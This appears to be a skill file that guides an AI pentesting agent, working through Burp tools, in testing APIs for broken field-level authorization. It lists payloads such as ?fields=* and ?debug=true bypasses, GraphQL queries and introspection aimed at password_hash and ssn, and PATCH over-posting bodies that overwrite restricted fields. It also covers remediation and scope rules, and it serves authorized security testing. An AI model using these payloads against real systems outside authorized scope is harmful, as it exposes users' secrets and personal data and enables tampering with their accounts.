---
skill: broken-object-property-level-authorization
name: Broken Object Property-Level Authorization (BOPLA)
version: 1.0.0
category: authorization
severity: high
owasp: [A01:2021]
cwe: [CWE-213, CWE-915, CWE-285]
tags: [vapt, authz, bopla, field-level, api]
mcp_tools: [send_http1_request, get_proxy_history, get_sitemap, set_active_editor_contents]
inputs: [target, endpoints, low_priv_account, admin_account, model_fields]
outputs: [findings.json, poc/, evidence/]
---

# Broken Object Property-Level Authorization (BOPLA)

## Purpose
Detect field-level authz failures — API returns fields the caller
shouldn't see (password_hash, SSN, internal_notes, cost_price,
admin_notes) or accepts updates to restricted fields.

## When to Use
- Any API returning JSON with fields.
- Any `GET` that returns user / account / order / product / invoice
  objects.
- Any `PUT`/`PATCH` accepting fields.
- Any GraphQL query/mutation.
- Any JSON:API / OData / REST with `?fields=` / `?include=`.
- Any API returning more data than the UI displays.
- Any endpoint that returns admin fields to low-priv users.

## Preconditions & Signals
- API returns fields the UI doesn't display.
- Admin UI shows extra fields (e.g., `internal_notes`, `password_hash`).
- Low-priv API calls return fields not visible in UI.
- `?fields=`, `?include=`, `?expand=`, `?select=` supported.
- GraphQL schema exposes all fields; query returns any.
- JSON:API / OData `?include=`, `?fields[]=`.
- API docs list fields; some should be privileged.

## Agent Workflow
1. **Map endpoints** — `get_sitemap` + `get_proxy_history` for
   object-returning endpoints.
2. **Baseline** — low-priv user calls the endpoint; capture all fields.
3. **Admin baseline** — admin calls the same endpoint; compare.
   - Fields present for admin but not for low-priv → correctly
     filtered.
   - Fields present for both → check if low-priv should see them.
4. **Identify sensitive fields** — check for:
   - `password`, `password_hash`, `passwordHash`, `pwd`
   - `salt`, `secret`, `api_key`, `apiKey`, `api_secret`, `token`
   - `ssn`, `social_security`, `tax_id`, `taxId`, `pan`, `credit_card`
   - `internal_notes`, `admin_notes`, `adminNotes`, `notes`
   - `cost_price`, `costPrice`, `margin`, `supplier_price`
   - `salary`, `commission_rate`, `bonus`
   - `created_by`, `updated_by`, `assigned_to`
   - `deleted_at`, `deletedAt`, `is_deleted`
   - `phone`, `address`, `dob`, `birthdate`
   - `last_login_ip`, `lastLoginIp`, `last_login_at`
   - `mfa_secret`, `totp_secret`
   - `login_attempts`, `failed_login_attempts`, `locked`
   - `internal`, `is_internal`, `debug_info`
   - `internal_metadata`, `admin_flags`
5. **Check API vs UI** — compare fields returned by API to fields
   shown in UI for low-priv user.
6. **Test field-filtering bypass**:
   - `?fields=*`
   - `?fields=password_hash,ssn`
   - `?fields=all`
   - `?include=password_hash`
   - `?include=*`
   - `?include=all`
   - `?expand=all`
   - `?expand=user.password_hash`
   - `?select=*`
   - `?select=password_hash`
   - `?fl=*` (Solr-style)
   - `$select=password_hash` (OData)
   - `$expand=*` (OData)
   - `?attrs=*`
   - `?keys=*`
   - `?properties=*`
   - `?projection=*`
   - `?view=full` / `?view=admin` / `?view=internal`
   - `?template=admin`
   - `?debug=true`
   - `?full=true`
   - `?verbose=true`
   - `?include_internal=true`
   - `?admin=true`
7. **Test JSON:API `include`** — `?include=user.password_hash`
8. **Test GraphQL** — query restricted fields directly:
   - `query { user(id: 1) { password_hash ssn } }`
   - Introspection to find hidden fields.
9. **Test write** — over-post restricted fields (cross-ref
   `59-mass-assignment`).
10. **Test GraphQL mutation** — update restricted fields.
11. **Test bulk response** — does bulk return all fields, while
    single-object returns filtered?
12. **Test versioned APIs** — `/v1/users/1` returns more than
    `/v2/users/1`.
13. **Test format variants** — `.json`, `.xml`, `.csv` return
    different fields.
14. **Test error responses** — do errors reveal field values?
15. **Test `?expand=` chain** — `?expand=user,order`, `?expand=*`.
16. **Test OData query**:
    - `?$select=password_hash`
    - `?$select=*`
    - `?$expand=*`
    - `?$filter=password_hash ne null`
17. **Test JSON:API sparse fieldsets**:
    - `?fields[user]=password_hash`
    - `?fields[user]=*`
18. **Test response transformation**:
    - `?transform=full`
    - `?format=admin`
19. **Confirm** — low-priv receives field they shouldn't see.
20. **Evidence** — low-priv request, response showing restricted
    field, admin response for comparison.

## Payload Library

**Field enumeration (compare low-priv vs admin)**
```http
GET /api/users/1 HTTP/1.1
Cookie: session=<low-priv>
```
vs
```http
GET /api/users/1 HTTP/1.1
Cookie: session=<admin>
```
(Compare field lists.)

**Sensitive field names to look for**
```
password
password_hash
passwordHash
pwd
salt
secret
api_key
apiKey
api_secret
apiSecret
token
access_token
accessToken
refresh_token
ssn
social_security
socialSecurityNumber
tax_id
taxId
pan
credit_card
creditCard
internal_notes
internalNotes
admin_notes
adminNotes
notes
cost_price
costPrice
cost
margin
supplier_price
supplierPrice
salary
commission_rate
commissionRate
bonus
created_by
createdBy
updated_by
updatedBy
assigned_to
assignedTo
deleted_at
deletedAt
is_deleted
isDeleted
phone
phone_number
phoneNumber
address
dob
birthdate
date_of_birth
last_login_ip
lastLoginIp
last_login_at
lastLoginAt
mfa_secret
mfaSecret
totp_secret
totpSecret
login_attempts
loginAttempts
failed_login_attempts
failedLoginAttempts
locked
is_locked
isLocked
internal
is_internal
isInternal
debug_info
debugInfo
internal_metadata
internalMetadata
admin_flags
adminFlags
```

**Field selection — common patterns**
```
?fields=*
?fields=all
?fields=password_hash
?fields=password_hash,ssn,internal_notes
?include=*
?include=all
?include=password_hash
?include=user.password_hash
?expand=*
?expand=all
?expand=user
?expand=user.password_hash
?select=*
?select=password_hash
?select=password_hash,ssn
?fl=*
?fl=password_hash
?attrs=*
?keys=*
?properties=*
?projection=*
?view=full
?view=admin
?view=internal
?view=debug
?template=admin
?template=full
?debug=true
?full=true
?verbose=true
?include_internal=true
?include_deleted=true
?admin=true
?show_all=true
?with_credentials=true
```

**JSON:API sparse fieldsets**
```
?fields[user]=password_hash
?fields[user]=*
?fields[users]=password_hash,ssn
?include=user.password_hash
?include=*
```

**OData**
```
?$select=password_hash
?$select=*
?$select=password_hash,ssn
?$expand=*
?$expand=user
?$expand=user($select=password_hash)
?$filter=password_hash ne null
```

**GraphQL — direct field query**
```graphql
query {
  user(id: "1") {
    id
    email
    password_hash
    ssn
    internal_notes
  }
}
```

**GraphQL — introspection to find hidden fields**
```graphql
query {
  __type(name: "User") {
    fields {
      name
      type { name }
    }
  }
}
```

**GraphQL — query all fields**
```graphql
query {
  user(id: "1") {
    __typename
  }
}
```
(Use introspection to enumerate.)

**GraphQL — fragment on type**
```graphql
fragment UserFields on User {
  id
  email
  password_hash
  ssn
  internal_notes
}
query {
  user(id: "1") { ...UserFields }
}
```

**GraphQL — alias bypass**
```graphql
query {
  user(id: "1") {
    a: password_hash
    b: ssn
  }
}
```

**GraphQL — mutation over-posting**
```graphql
mutation {
  updateUser(id: "1", password_hash: "x", ssn: "000-00-0000") {
    id
  }
}
```

**Versioned API comparison**
```
GET /api/v1/users/1  -> full fields
GET /api/v2/users/1  -> filtered fields
```
(Same session, compare.)

**Format variants**
```
GET /api/users/1.json
GET /api/users/1.xml
GET /api/users/1.csv
GET /api/users/1?format=json
GET /api/users/1?format=xml
GET /api/users/1?format=csv
```
(Do all formats return same fields?)

**Bulk vs single comparison**
```
GET /api/users        -> list (filtered)
GET /api/users/1      -> detail (filtered)
GET /api/users?ids=1  -> bulk (same as list?)
GET /api/users/export -> full?
```

**Error-based field leak**
```
GET /api/users/999999  -> error may reveal field names
GET /api/users/invalid -> error may reveal schema
POST /api/users {"password_hash": "x"} -> validation error reveals
```

**JSON:API `fields[type]` bypass**
```
?fields[users]=password_hash,ssn,internal_notes
?fields[users]=*
```

**REST `_source` / `_fields` (Elasticsearch)**
```
GET /api/search?q=x&_source=*
GET /api/search?q=x&_source=password_hash,ssn
GET /api/search?q=x&_source_includes=*
GET /api/search?q=x&_source_excludes=password_hash
```

**Solr `fl`**
```
GET /solr/collection/select?q=*&fl=*
GET /solr/collection/select?q=*&fl=password_hash
```

**Debug mode**
```
GET /api/users/1?debug=true
GET /api/users/1?debug=1
GET /api/users/1?trace=true
GET /api/users/1?verbose=true
GET /api/users/1?show_internal=true
```

**Response transformation**
```
GET /api/users/1?transform=full
GET /api/users/1?format=admin
GET /api/users/1?view=admin
GET /api/users/1?template=admin
GET /api/users/1?admin=true
```

**GraphQL — directive bypass**
```graphql
query {
  user(id: "1") {
    id
    password_hash @include(if: true)
  }
}
```

**Field-level write via `PUT`/`PATCH`**
```http
PATCH /api/users/1 HTTP/1.1
Cookie: session=<low-priv>
Content-Type: application/json

{"password_hash": "xxx", "ssn": "000-00-0000", "internal_notes": "pwned"}
```
(Cross-ref `59-mass-assignment`.)

**Field-level write via GraphQL mutation**
```graphql
mutation {
  updateUser(id: "1", password_hash: "xxx", internal_notes: "pwned") {
    id
  }
}
```

**Field-level via JSON:API PATCH**
```http
PATCH /api/users/1 HTTP/1.1
Content-Type: application/vnd.api+json

{
  "data": {
    "type": "users",
    "id": "1",
    "attributes": {
      "password_hash": "xxx",
      "internal_notes": "pwned"
    }
  }
}
```

**Field-level via OData PATCH**
```http
PATCH /api/users(1) HTTP/1.1
Content-Type: application/json

{"password_hash": "xxx", "internal_notes": "pwned"}
```

**Field-level via form**
```http
POST /api/users/1 HTTP/1.1
Content-Type: application/x-www-form-urlencoded

_method=PATCH&password_hash=xxx&internal_notes=pwned
```

**Field-level via XML**
```xml
PUT /api/users/1 HTTP/1.1
Content-Type: application/xml

<user>
  <password_hash>xxx</password_hash>
  <internal_notes>pwned</internal_notes>
</user>
```

**Response filtering check — what fields are returned**
```
Compare:
- GET /api/me    -> should show "self" fields
- GET /api/users/1 (low-priv)  -> should show "public" fields
- GET /api/users/1 (admin)     -> shows "admin" fields
```
(If low-priv sees admin fields → BOPLA.)

**Field-level via `Prefer` header**
```http
Prefer: return=representation
Prefer: return=minimal
Prefer: handling=strict
```

**Field-level via `Accept` header**
```http
Accept: application/vnd.api+json
Accept: application/json
Accept: application/xml
```

**Field-level via content negotiation**
```
GET /api/users/1
Accept: application/vnd.api+json; ext="https://target/ext/full"
```

**Field-level via query `include`**
```
GET /api/users/1?include=password_hash,ssn,internal_notes
```

**Field-level via custom projection header**
```http
X-Fields: password_hash,ssn
X-Projection: *
X-View: admin
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| Low-priv response includes `password_hash` | BOPLA confirmed |
| Low-priv response includes `ssn` | Confirmed, high impact |
| Low-priv response includes `internal_notes` | Confirmed |
| Low-priv response includes `cost_price` | Confirmed (business) |
| Low-priv response includes `api_key` | Confirmed, critical |
| `?fields=*` returns all fields | Confirmed |
| `?include=*` returns restricted | Confirmed |
| `?debug=true` returns debug fields | Confirmed |
| GraphQL returns restricted field | Confirmed |
| PATCH accepts `password_hash` | Confirmed (write BOPLA) |
| Versioned API difference | Confirmed |
| Format variant difference | Confirmed |
| Bulk returns more than single | Confirmed |

## False Positives
- Field is genuinely public / safe to expose.
- Field value is null/redacted for low-priv.
- Field value is masked (e.g., `****1234`).
- Response returns 200 but field value is empty.
- WAF blocks request.
- Field is included but empty because no data.
- Admin and low-priv both see field (it's not restricted).

## Burp MCP Hooks
- `get_sitemap` + `get_proxy_history` to enumerate object-returning
  endpoints and field lists.
- `send_http1_request` for each probe.
- `set_active_editor_contents` for Repeater; use with Intruder for
  field-name fuzzing.
- Compare responses across low-priv vs admin; look for extra fields.
- For GraphQL, capture queries from history; add restricted fields to
  query; send via `send_http1_request`.
- Use response diffing to identify field differences.

## Reporting
Endpoint, field, low-priv session, response showing field value,
comparison to admin, impact (PII disclosure, business data leak,
secret exposure), CVSS.

## Remediation
- Serialise responses with explicit field allowlists per role.
- Do not return full model objects to clients.
- Use DTOs / value objects with only allowed fields.
- Use serializer libraries with field-level authz (Pundit, CanCan,
  Django REST Framework serializers, Laravel API Resources).
- Use GraphQL field-level resolvers with authz checks.
- Do not trust client-side field selection (`?fields=*`).
- Validate `?fields` / `?include` against allowlist.
- Do not expose internal / admin fields to low-priv.
- Do not expose `password_hash` / `secret` / `api_key` ever.
- Versioned API: ensure old versions enforce same authz.
- Do not expose debug fields in production.
- Audit field access.
- Log and alert on suspicious field access.
- Test BOPLA in CI (contract tests).

## Safety & Rules
- Authorized scope only.
- Use provided test accounts (low-priv and admin).
- Do not access real user data.
- Do not exfiltrate sensitive field values.
- Stop at proof.
- Clean up test artifacts.
- Log every request.

## References
- OWASP: "BOPLA"
- OWASP API Security Top 10 2023: API3 (BOPLA)
- CWE-213 / CWE-915 / CWE-285
- OWASP ASVS V4.1
- PortSwigger: "Information disclosure"